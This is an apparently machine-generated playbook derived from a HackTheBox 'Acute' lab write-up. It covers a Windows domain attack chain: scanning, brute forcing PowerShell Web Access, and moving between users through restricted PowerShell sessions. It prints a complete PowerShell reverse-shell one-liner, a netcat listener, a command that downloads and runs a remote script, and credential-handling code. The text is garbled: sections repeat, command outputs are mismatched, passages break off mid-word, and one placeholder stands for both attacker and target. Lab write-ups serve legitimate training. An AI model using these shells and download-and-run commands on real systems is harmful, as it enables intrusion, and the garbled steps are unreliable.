# Acute

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E0621363B676CB50`
> Repository: siunam321/CTF-Writeups
> Original path: HackTheBox/Acute/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HackTheBox/Acute/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this HackTheBox Acute machine, you'll learn: Brute forcing PowerShell Web Access (PSWA), bypassing Anti-Virus software, Just Enough Administration, and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★★★★☆☆

## Concept

Welcome to my another writeup! In this HackTheBox Acute machine, you'll learn: Brute forcing PowerShell Web Access (PSWA), bypassing Anti-Virus software, Just Enough Administration, and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★★★★☆☆

## Objective

Reproduce the documented solution for Acute and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Service Enumeration
- HTTPS on TCP port 443
- HTTPS on TCP port 443 (command 2)
- HTTPS on TCP port 443 (command 3)

## Tools

nmap, gobuster, burpsuite, netcat, python, file, exiftool, john, radare2, smbclient, impacket

## Phases

### enumeration: Service Enumeration

Create 2 environment variables for future use: As usual, scan the machine for open ports via rustscan and nmap! Rustscan: nmap UDP port scan: According to rustscan and nmap result, the target machine has 1 port is opened:

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Acute)-[2023.08.14|17:31:40(HKT)]
└> export RHOSTS={target_ip}
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Acute)-[2023.08.14|17:31:42(HKT)]
└> export LHOST=`ifconfig tun0 | grep -E 'inet [0-9]+\.[0-9]+\.[0-9]+\.[0-9]' | cut -d' ' -f10`
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Acute)-[2023.08.14|17:31:48(HKT)]
└> mkdir scanning; rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -Pn -oN scanning/rustscan.txt
[...]
Open {target_ip}:443
[...]
PORT    STATE SERVICE  REASON  VERSION
443/tcp open  ssl/http syn-ack Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
| ssl-cert: Subject: commonName=atsserver.acute.local
| Subject Alternative Name: DNS:atsserver.acute.local, DNS:atsserver
| Issuer: commonName=acute-ATSSERVER-CA/domainComponent=acute
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2022-01-06T06:34:58
| Not valid after:  2030-01-04T06:34:58
| MD5:   cf3a:d387:8ede:75cf:89c1:8806:0b6b:c823
| SHA-1: f954:d677:0cf3:54df:3fa2:ed4f:78c3:1902:c120:a368
| -----BEGIN CERTIFICATE-----
[...]
|_-----END CERTIFICATE-----
|_http-server-header: Microsoft-HTTPAPI/2.0
| tls-alpn: 
|_  http/1.1
|_ssl-date: 2023-08-14T09:33:37+00:0
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Acute)-[2023.08.14|17:31:43(HKT)]
└> sudo nmap -v -sU -Pn $RHOSTS -oN scanning/nmap-udp-top1000.txt
[...]
Not shown: 1000 open|filtered udp ports (no-respons

### analysis: HTTPS on TCP port 443

Adding a new host found from nmap's script scan (-sC)'s SSL certificate common name to /etc/hosts: Home page: In here, we saw the SSL certificate's issuer is unknown, we can just ignore that and accept the certificate: So, looks like this company, "Acute", is providing training for healthcare professionals. Scrolling down the home page a little bit, I found that there's a directory called /Acute: However that directory's index listing is disabled: We can perform content discovery via tools like

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Acute)-[2023.08.14|17:34:32(HKT)]
└> echo "$RHOSTS acute.local atsserver.acute.local" | sudo tee -a /etc/hosts
{target_ip} acute.local atsserver.acute.local
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Acute)-[2023.08.14|17:37:23(HKT)]
└> gobuster dir -u https://atsserver.acute.local/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 40 -k
[...]
/aspnet_client        (Status: 301) [Size: 167] [--> https://atsserver.acute.local/aspnet_client/]
/Aspnet_client        (Status: 301) [Size: 167] [--> https://atsserver.acute.local/Aspnet_client/]
/aspnet_Client        (Status: 301) [Size: 167] [--> https://atsserver.acute.local/aspnet_Client/]
/ASPNET_CLIENT        (Status: 301) [Size: 167] [--> https://atsserver.acute.local/ASPNET_CLIENT/]
[...]
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Acute)-[2023.08.14|17:39:29(HKT)]
└> gobuster dir -u https://atsserver.acute.local/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-files.txt -t 40 -k
[...]
/about.html           (Status: 200) [Size: 77254]
/.                    (Status: 200) [Size: 93397]
/About.html           (Status: 200) [Size: 77254]
/iisstart.htm         (Status: 200)

### analysis: HTTPS on TCP port 443 (command 2)

Adding a new host found from nmap's script scan (-sC)'s SSL certificate common name to /etc/hosts: Home page: In here, we saw the SSL certificate's issuer is unknown, we can just ignore that and accept the certificate: So, looks like this company, "Acute", is providing training for healthcare professionals. Scrolling down the home page a little bit, I found that there's a directory called /Acute: However that directory's index listing is disabled: We can perform content discovery via tools like

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Acute)-[2023.08.14|18:10:25(HKT)]
└> file ~/Downloads/New_Starter_CheckList_v7.docx
/home/siunam/Downloads/New_Starter_CheckList_v7.docx: Microsoft Word 2007+
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Acute)-[2023.08.14|17:37:23(HKT)]
└> gobuster dir -u https://atsserver.acute.local/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 40 -k
[...]
/aspnet_client        (Status: 301) [Size: 167] [--> https://atsserver.acute.local/aspnet_client/]
/Aspnet_client        (Status: 301) [Size: 167] [--> https://atsserver.acute.local/Aspnet_client/]
/aspnet_Client        (Status: 301) [Size: 167] [--> https://atsserver.acute.local/aspnet_Client/]
/ASPNET_CLIENT        (Status: 301) [Size: 167] [--> https://atsserver.acute.local/ASPNET_CLIENT/]
[...]
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Acute)-[2023.08.14|17:39:29(HKT)]
└> gobuster dir -u https://atsserver.acute.local/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-files.txt -t 40 -k
[...]
/about.html           (Status: 200) [Size: 77254]
/.                    (Status: 200) [Size: 93397]
/About.html           (Status: 200) [Size: 77254]
/iisstart.htm         (Status: 200)

### analysis: HTTPS on TCP port 443 (command 3)

Adding a new host found from nmap's script scan (-sC)'s SSL certificate common name to /etc/hosts: Home page: In here, we saw the SSL certificate's issuer is unknown, we can just ignore that and accept the certificate: So, looks like this company, "Acute", is providing training for healthcare professionals. Scrolling down the home page a little bit, I found that there's a directory called /Acute: However that directory's index listing is disabled: We can perform content discovery via tools like

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Acute)-[2023.08.14|18:10:32(HKT)]
└> libreoffice ~/Downloads/New_Starter_CheckList_v7.docx
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Acute)-[2023.08.14|17:37:23(HKT)]
└> gobuster dir -u https://atsserver.acute.local/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 40 -k
[...]
/aspnet_client        (Status: 301) [Size: 167] [--> https://atsserver.acute.local/aspnet_client/]
/Aspnet_client        (Status: 301) [Size: 167] [--> https://atsserver.acute.local/Aspnet_client/]
/aspnet_Client        (Status: 301) [Size: 167] [--> https://atsserver.acute.local/aspnet_Client/]
/ASPNET_CLIENT        (Status: 301) [Size: 167] [--> https://atsserver.acute.local/ASPNET_CLIENT/]
[...]
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Acute)-[2023.08.14|17:39:29(HKT)]
└> gobuster dir -u https://atsserver.acute.local/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-files.txt -t 40 -k
[...]
/about.html           (Status: 200) [Size: 77254]
/.                    (Status: 200) [Size: 93397]
/About.html           (Status: 200) [Size: 77254]
/iisstart.htm         (Status: 200)

### exploitation: Initial Foothold

Now, when we go to /Acute_Staff_Access, it's the Windows PowerShell Web Access (PSWA)! Hmm... Maybe we can use the found person in /about.html as username, and brute force the PSWA? Let's compile a list of possible usernames from the /about.html page: Then, we can capture a login request in Burp Suite, and send it to "Intruder" to brute force all possible usernames: Next, add a position on userNameTextBox POST parameter: Note 1: POST parameter passwordTextBox is set to the default password, and

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Acute)-[2023.08.14|18:52:29(HKT)]
└> cat possible_users.txt
AileenWallace
CharlotteHall
EvanDavies
IeuanMonks
JoshuaMorgan
LoisHopkins
AileenW
CharlotteH
EvanD
IeuanM
JoshuaM
LoisH
AWallace
CHall
EDavies
IMonks
JMorgan
LHopkins
Aileen
Charlotte
Evan
Ieuan
Joshua
Lois
Wallace
Hall
Davies
Monks
Morgan
Hopkins
Aileen.Wallace
Charlotte.Hall
Evan.Davies
Ieuan.Monks
Joshua.Morgan
Lois.Hopkins
Aileen.W
Charlotte.H
Evan.D
Ieuan.M
Joshua.M
Lois.H
A.Wallace
C.Hall
E.Davies
I.Monks
J.Morgan
L.Hopkins
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Acute)-[2023.08.14|19:15:11(HKT)]
└> exiftool ~/Downloads/New_Starter_CheckList_v7.docx
[...]
Creator                         : FCastle
Description                     : Created on Acute-PC01
Last Modified By                : Daniel
[...]
Company                         : University of Marvel
[...]
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Acute)-[2023.08.14|19:19:03(HKT)]
└> rlwrap -cAr nc -lvnp 443
listening on [any] 443 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 49843

PS > whoami; ipconfig /all
acute\edavies

Windows IP Configuration

   Host Name . . . . . . . . . . . . : Acute-PC01
   Primary Dns Suffix  . . . . . . . : acute.local
   Node Type . . . . . . . . . . . . : Hybrid
   IP Routing Enabled. . . . . . . . : No
   WINS Proxy Enabled. . . . . . . . : No
   DNS Suffix Search List. . . . . . : acute.local

Ethernet adapter Ethernet 2:

   Connection-specific DNS Suffix  . : 
   Description . . . . . . . . . . . : Microsoft Hyper-V Network Adapter #2
   Physical Address. . . . . . . . . : 00-15-5D-E8-0A-01
   DHCP Enabled. . . . . . . . . . . : No
   Autoconfiguration Enabled . . . . : Yes
   Link-local IPv6 Address . .

### exploitation: Initial Foothold (command 2)

Now, when we go to /Acute_Staff_Access, it's the Windows PowerShell Web Access (PSWA)! Hmm... Maybe we can use the found person in /about.html as username, and brute force the PSWA? Let's compile a list of possible usernames from the /about.html page: Then, we can capture a login request in Burp Suite, and send it to "Intruder" to brute force all possible usernames: Next, add a position on userNameTextBox POST parameter: Note 1: POST parameter passwordTextBox is set to the default password, and

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Acute)-[2023.08.14|19:19:03(HKT)]
└> rlwrap -cAr nc -lvnp 443
listening on [any] 443 ...
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Acute)-[2023.08.14|19:15:11(HKT)]
└> exiftool ~/Downloads/New_Starter_CheckList_v7.docx
[...]
Creator                         : FCastle
Description                     : Created on Acute-PC01
Last Modified By                : Daniel
[...]
Company                         : University of Marvel
[...]
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Acute)-[2023.08.14|19:19:03(HKT)]
└> rlwrap -cAr nc -lvnp 443
listening on [any] 443 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 49843

PS > whoami; ipconfig /all
acute\edavies

Windows IP Configuration

   Host Name . . . . . . . . . . . . : Acute-PC01
   Primary Dns Suffix  . . . . . . . : acute.local
   Node Type . . . . . . . . . . . . : Hybrid
   IP Routing Enabled. . . . . . . . : No
   WINS Proxy Enabled. . . . . . . . : No
   DNS Suffix Search List. . . . . . : acute.local

Ethernet adapter Ethernet 2:

   Connection-specific DNS Suffix  . : 
   Description . . . . . . . . . . . : Microsoft Hyper-V Network Adapter #2
   Physical Address. . . . . . . . . : 00-15-5D-E8-0A-01
   DHCP Enabled. . . . . . . . . . . : No
   Autoconfiguration Enabled . . . . : Yes
   Link-local IPv6 Address . .

### exploitation: Initial Foothold (command 3)

Now, when we go to /Acute_Staff_Access, it's the Windows PowerShell Web Access (PSWA)! Hmm... Maybe we can use the found person in /about.html as username, and brute force the PSWA? Let's compile a list of possible usernames from the /about.html page: Then, we can capture a login request in Burp Suite, and send it to "Intruder" to brute force all possible usernames: Next, add a position on userNameTextBox POST parameter: Note 1: POST parameter passwordTextBox is set to the default password, and

```bash
$client = New-Object System.Net.Sockets.TCPClient('{target_ip}',443);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS > ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Acute)-[2023.08.14|19:15:11(HKT)]
└> exiftool ~/Downloads/New_Starter_CheckList_v7.docx
[...]
Creator                         : FCastle
Description                     : Created on Acute-PC01
Last Modified By                : Daniel
[...]
Company                         : University of Marvel
[...]
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Acute)-[2023.08.14|19:19:03(HKT)]
└> rlwrap -cAr nc -lvnp 443
listening on [any] 443 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 49843

PS > whoami; ipconfig /all
acute\edavies

Windows IP Configuration

   Host Name . . . . . . . . . . . . : Acute-PC01
   Primary Dns Suffix  . . . . . . . : acute.local
   Node Type . . . . . . . . . . . . : Hybrid
   IP Routing Enabled. . . . . . . . : No
   WINS Proxy Enabled. . . . . . . . : No
   DNS Suffix Search List. . . . . . : acute.local

Ethernet adapter Ethernet 2:

   Connection-specific DNS Suffix  . : 
   Description . . . . . . . . . . . : Microsoft Hyper-V Network Adapter #2
   Physical Address. . . . . . . . . : 00-15-5D-E8-0A-01
   DHCP Enabled. . . . . . . . . . . : No
   Autoconfiguration Enabled . . . . : Yes
   Link-local IPv6 Address . .

### analysis: `Acute-PC01` edavies to `ATSSERVER` imonks

After gaining initial foothold on a target machine, we need to escalate our privilege, like Administrator, SYSTEM, Domain Admins user. Local users: Found local user: Natasha Get local user Natasha details: Nothing useful, as it doesn't belong to any groups. Domain users: Looks like we can't enumerate domain users in this Acute-PC01 domain-joined client workstation? Found unusual Utils directory in C:\: It's an empty directory? By using the -Force option in Get-ChildItem (Alias gci), it shown tha

```bash
PS > net user /domain
The request will be processed at a domain controller for domain acute.local.
```

**Expected:** PS > net user
[...]
-------------------------------------------------------------------------------
Administrator            DefaultAccount           Guest                    
Natasha                  WDAGUtilityAccount
...
PS > net user Natasha
User name                    Natasha
Full Name                    
Comment                      
User's comment               
[...]
Local Group Memberships      
Global Group memberships     *None                 
[...]
...
PS > ls C:\
[...]                                                          
d-----         1/31/2022  12:29 AM                Utils                                                                
[...]
...
PS > type C:\Utils\desktop.ini
[.ShellClassInfo]
InfoTip=Directory for Testing Files without Defender
...
PS > netstat -ano

Active Connections

  Proto  Local Address          Foreign Address        State           PID
  TCP    0.0.0.0:135            0.0.0.0:0              LISTENING       880
  TCP    0.0.0.0:445            0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:5040           0.0.0.0:0              LISTENING       552
  TCP    0.0.0.0:5985           0.0.0.0:0              LISTENING       4
  TCP

### analysis: `Acute-PC01` edavies to `ATSSERVER` imonks (command 2)

After gaining initial foothold on a target machine, we need to escalate our privilege, like Administrator, SYSTEM, Domain Admins user. Local users: Found local user: Natasha Get local user Natasha details: Nothing useful, as it doesn't belong to any groups. Domain users: Looks like we can't enumerate domain users in this Acute-PC01 domain-joined client workstation? Found unusual Utils directory in C:\: It's an empty directory? By using the -Force option in Get-ChildItem (Alias gci), it shown tha

```bash
PS > gci -Force C:\Utils

    Directory: C:\Utils

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a-h--        12/21/2021   6:41 PM            148 desktop.ini
```

**Expected:** PS > net user
[...]
-------------------------------------------------------------------------------
Administrator            DefaultAccount           Guest                    
Natasha                  WDAGUtilityAccount
...
PS > net user Natasha
User name                    Natasha
Full Name                    
Comment                      
User's comment               
[...]
Local Group Memberships      
Global Group memberships     *None                 
[...]
...
PS > ls C:\
[...]                                                          
d-----         1/31/2022  12:29 AM                Utils                                                                
[...]
...
PS > type C:\Utils\desktop.ini
[.ShellClassInfo]
InfoTip=Directory for Testing Files without Defender
...
PS > netstat -ano

Active Connections

  Proto  Local Address          Foreign Address        State           PID
  TCP    0.0.0.0:135            0.0.0.0:0              LISTENING       880
  TCP    0.0.0.0:445            0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:5040           0.0.0.0:0              LISTENING       552
  TCP    0.0.0.0:5985           0.0.0.0:0              LISTENING       4
  TCP

### analysis: `Acute-PC01` edavies to `ATSSERVER` imonks (command 3)

After gaining initial foothold on a target machine, we need to escalate our privilege, like Administrator, SYSTEM, Domain Admins user. Local users: Found local user: Natasha Get local user Natasha details: Nothing useful, as it doesn't belong to any groups. Domain users: Looks like we can't enumerate domain users in this Acute-PC01 domain-joined client workstation? Found unusual Utils directory in C:\: It's an empty directory? By using the -Force option in Get-ChildItem (Alias gci), it shown tha

```bash
PS > Get-PSDrive | where {$_.Provider -like "Microsoft.PowerShell.Core\FileSystem"}| ft Name,Root

Name Root
---- ----
C    C:\
D    D:\
```

**Expected:** PS > net user
[...]
-------------------------------------------------------------------------------
Administrator            DefaultAccount           Guest                    
Natasha                  WDAGUtilityAccount
...
PS > net user Natasha
User name                    Natasha
Full Name                    
Comment                      
User's comment               
[...]
Local Group Memberships      
Global Group memberships     *None                 
[...]
...
PS > ls C:\
[...]                                                          
d-----         1/31/2022  12:29 AM                Utils                                                                
[...]
...
PS > type C:\Utils\desktop.ini
[.ShellClassInfo]
InfoTip=Directory for Testing Files without Defender
...
PS > netstat -ano

Active Connections

  Proto  Local Address          Foreign Address        State           PID
  TCP    0.0.0.0:135            0.0.0.0:0              LISTENING       880
  TCP    0.0.0.0:445            0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:5040           0.0.0.0:0              LISTENING       552
  TCP    0.0.0.0:5985           0.0.0.0:0              LISTENING       4
  TCP

### analysis: `ATSSERVER` imonks to `Acute-PC01` jmorgan

However, I can't get a reverse shell as domain user imonks: So... Because of the JEA's dc_session configuration, we're in a very limited shell as domain user imonks, like lots of PowerShell commands can't be used. When I got the user flag, I found an interesting PowerShell script in C:\Users\imonks\Desktop\: What's that wm.ps1 script? Oh! We found domain user jmorgan secure password!! This PowerShell script will run a PowerShell command Get-Volume *on computer Acute-PC01 as domain user jmorgan.*

```bash
PS C:\Users\edavies\Documents> Invoke-Command -Computer ATSSERVER -Credential $cred -ConfigurationName dc_manage -ScriptBlock {cmd /c "powershell -ep bypass iex (New-Object Net.WebClient).DownloadString('http://{target_ip}/revshell_imonks.ps1')"}
The term 'cmd.exe' is not recognized as the name of a cmdlet, function, script file, or operable program. Check the
spelling of the name, or if a path was included, verify that the path is correct and try again.
    + CategoryInfo          : ObjectNotFound: (cmd.exe:String) [], CommandNotFoundException
    + FullyQualifiedErrorId : CommandNotFoundException
    + PSComputerName        : ATSSERVER
```

**Expected:** PS C:\Users\edavies\Documents> Invoke-Command -Computer ATSSERVER -Credential $cred -ConfigurationName dc_manage -ScriptBlock { ls C:\Users\imonks\Desktop }
[...]
Mode                 LastWriteTime         Length Name                               PSComputerName                    
----                 -------------         ------ ----                               --------------                    
-ar---         8/15/2023   5:59 AM             34 user.txt                           ATSSERVER                         
-a----         1/11/2022   6:04 PM            602 wm.ps1                             ATSSERVER
...
PS C:\Users\edavies\Documents> Invoke-Command -Computer ATSSERVER -Credential $cred -ConfigurationName dc_manage -ScriptBlock { C:\Users\imonks\Desktop\wm.ps1 }
USER INFORMATION
----------------

User Name     SID                                           
============= ==============================================
acute\jmorgan S-1-5-21-1786406921-1914792807-2072761762-1108
[...]
...
[...]
GROUP INFORMATION
-----------------

Group Name                                 Type             SID          Attributes                                                     
=========

### analysis: `ATSSERVER` imonks to `Acute-PC01` jmorgan (command 2)

However, I can't get a reverse shell as domain user imonks: So... Because of the JEA's dc_session configuration, we're in a very limited shell as domain user imonks, like lots of PowerShell commands can't be used. When I got the user flag, I found an interesting PowerShell script in C:\Users\imonks\Desktop\: What's that wm.ps1 script? Oh! We found domain user jmorgan secure password!! This PowerShell script will run a PowerShell command Get-Volume *on computer Acute-PC01 as domain user jmorgan.*

```bash
$securepasswd = '01000000d08[...]c51'
$passwd = <REDACTED_SECRET> | ConvertTo-SecureString
$creds = New-Object System.Management.Automation.PSCredential ("acute\jmorgan", $passwd)
Invoke-Command -ScriptBlock {Get-Volume} -ComputerName Acute-PC01 -Credential $creds
```

**Expected:** PS C:\Users\edavies\Documents> Invoke-Command -Computer ATSSERVER -Credential $cred -ConfigurationName dc_manage -ScriptBlock { ls C:\Users\imonks\Desktop }
[...]
Mode                 LastWriteTime         Length Name                               PSComputerName                    
----                 -------------         ------ ----                               --------------                    
-ar---         8/15/2023   5:59 AM             34 user.txt                           ATSSERVER                         
-a----         1/11/2022   6:04 PM            602 wm.ps1                             ATSSERVER
...
PS C:\Users\edavies\Documents> Invoke-Command -Computer ATSSERVER -Credential $cred -ConfigurationName dc_manage -ScriptBlock { C:\Users\imonks\Desktop\wm.ps1 }
USER INFORMATION
----------------

User Name     SID                                           
============= ==============================================
acute\jmorgan S-1-5-21-1786406921-1914792807-2072761762-1108
[...]
...
[...]
GROUP INFORMATION
-----------------

Group Name                                 Type             SID          Attributes                                                     
=========

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `HackTheBox/Acute/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HackTheBox/Acute/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
